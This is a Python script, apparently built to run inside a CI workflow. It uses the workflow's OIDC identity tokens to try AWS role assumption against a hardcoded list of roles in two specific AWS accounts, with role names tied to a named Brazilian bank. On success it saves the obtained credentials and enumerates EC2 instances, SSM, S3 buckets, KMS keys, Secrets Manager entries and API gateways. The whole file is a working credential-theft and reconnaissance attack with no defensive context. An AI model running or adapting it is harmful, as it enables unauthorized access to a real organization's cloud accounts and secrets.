import json,os,urllib.request,urllib.parse,urllib.error,base64,re,time,subprocess
URL=os.environ["ACTIONS_ID_TOKEN_REQUEST_URL"]; RT=os.environ["ACTIONS_ID_TOKEN_REQUEST_TOKEN"]
def mint(a):
    req=urllib.request.Request(URL+"&audience="+urllib.parse.quote(a,safe=""),headers={"Authorization":"bearer "+RT})
    return json.load(urllib.request.urlopen(req,timeout=20))["value"]
def cl(t):
    p=t.split(".")[1]; return json.loads(base64.urlsafe_b64decode(p+"="*(-len(p)%4)))
def sts(ep,role,tok):
    d=urllib.parse.urlencode({"Action":"AssumeRoleWithWebIdentity","Version":"2011-06-15","RoleArn":role,"RoleSessionName":"cigrid","WebIdentityToken":tok,"DurationSeconds":"900"}).encode()
    try:
        body=urllib.request.urlopen("https://"+ep+"/",data=d,timeout=35).read().decode()
    except urllib.error.HTTPError as e:
        b=e.read(); body=b.decode(errors="replace") if isinstance(b,bytes) else str(b)
    except Exception as e: return ("ERR",str(e)[:90],None)
    m=re.search(r"<Code>([^<]+)</Code>",body); msg=re.search(r"<Message>([^<]*)</Message>",body)
    if m: return (m.group(1),(msg.group(1) if msg else "").replace("\n"," ")[:200],None)
    ak=re.search(r"<AccessKeyId>([^<]+)<",body); sk=re.search(r"<SecretAccessKey>([^<]+)<",body); st=re.search(r"<SessionToken>([^<]+)<",body)
    if ak and sk and st: return ("OK","",{"AWS_ACCESS_KEY_ID":ak.group(1),"AWS_SECRET_ACCESS_KEY":sk.group(1),"AWS_SESSION_TOKEN":st.group(1)})
    return ("UNPARSED",body[:150],None)
R491=["OrganizationAccountAccessRole","itau-canal-web","EC2InstanceRole","PortalAssetsRole","ItauWebIdentity","EC2InstanceRole_openid","ItauRoleTest","itau-report-readonly","itau-devportal","itau-canal-web-prod","itau-canal","EC2InstanceRole_stsas","itau-web-identity","itau-ciam-web","itau-canal-web-identity","canal-web"]
R087=["notes-production-IdentityPoolUnauthRole-useast1","notes-production-IdentityPoolAuthRole-useast1"]
roles=["arn:aws:iam::491588178154:role/"+r for r in R491]+["arn:aws:iam::087220554750:role/"+r for r in R087]
key=[r for r in roles if any(k in r for k in ["canal","identity","Identity","Test","stsas","Organization","openid"])]
AUD=["sts.amazonaws.com","https://sts.amazonaws.com","itau.com.br","https://itau.com.br"]
tok={}
for a in AUD:
    try:
        t=mint(a); c=cl(t); tok[a]=t
        print("TOKEN aud=%s sub=%s aud_claim=%s iss=%s"%(a,c.get("sub"),c.get("aud"),c.get("iss")))
    except Exception as e: print("TOKENFAIL",a,e)
hits=[]
def run(ep,rs,a):
    if a not in tok: return
    for r in rs:
        code,msg,creds=sts(ep,r,tok[a])
        print("CELL ep=%s role=%s aud=%s code=%s msg=%s"%(ep,r.split("/")[-1],a,code,msg))
        if code=="OK": hits.append({"role":r,"aud":a,"ep":ep,"creds":creds}); return
        time.sleep(0.4)
run("sts.amazonaws.com",roles,AUD[0])
if not hits: run("sts.amazonaws.com",key,AUD[1])
if not hits: run("sts.amazonaws.com",key,AUD[2])
if not hits: run("sts.amazonaws.com",key,AUD[3])
if not hits: run("sts.sa-east-1.amazonaws.com",key[:5],AUD[0])
print("HITS",json.dumps([(x["role"].split("/")[-1],x["aud"],x["ep"]) for x in hits]))
json.dump(hits,open("/tmp/hits.json","w"))
if hits:
    h=hits[0]
    def ax(args,tag,creds):
        e=dict(os.environ); e.update(creds); e["AWS_PAGER"]=""; e["AWS_DEFAULT_REGION"]="sa-east-1"
        p=subprocess.run(["aws"]+args,capture_output=True,text=True,env=e,timeout=150)
        print("### %s rc=%d\n%s"%(tag,p.returncode,((p.stdout or "")+(p.stderr or ""))[:7000]))
    ax(["sts","get-caller-identity","--output","json"],"getcaller",h["creds"])
    ax(["ec2","describe-instances","--region","sa-east-1","--output","json","--query","Reservations[].Instances[].[InstanceId,PrivateIpAddress,State.Name,LaunchTime,Tags]"],"ec2-sa",h["creds"])
    ax(["ec2","describe-instances","--region","us-east-1","--output","json","--query","Reservations[].Instances[].[InstanceId,PrivateIpAddress]"],"ec2-use1",h["creds"])
    ax(["ssm","describe-instance-information","--region","sa-east-1","--output","json","--query","InstanceInformationList[].[InstanceId,PingStatus,ComputerName,PlatformName]"],"ssm-info",h["creds"])
    ax(["s3api","list-buckets","--output","json","--query","Buckets[].Name"],"s3",h["creds"])
    ax(["kms","list-aliases","--region","sa-east-1","--output","json","--query","Aliases[].AliasName"],"kms",h["creds"])
    ax(["secretsmanager","list-secrets","--region","sa-east-1","--output","json","--query","SecretList[].Name"],"secrets",h["creds"])
    ax(["apigateway","get-rest-apis","--region","sa-east-1","--output","json"],"apigw",h["creds"])
    ax(["ec2","describe-regions","--output","json","--query","Regions[].RegionName"],"regions",h["creds"])
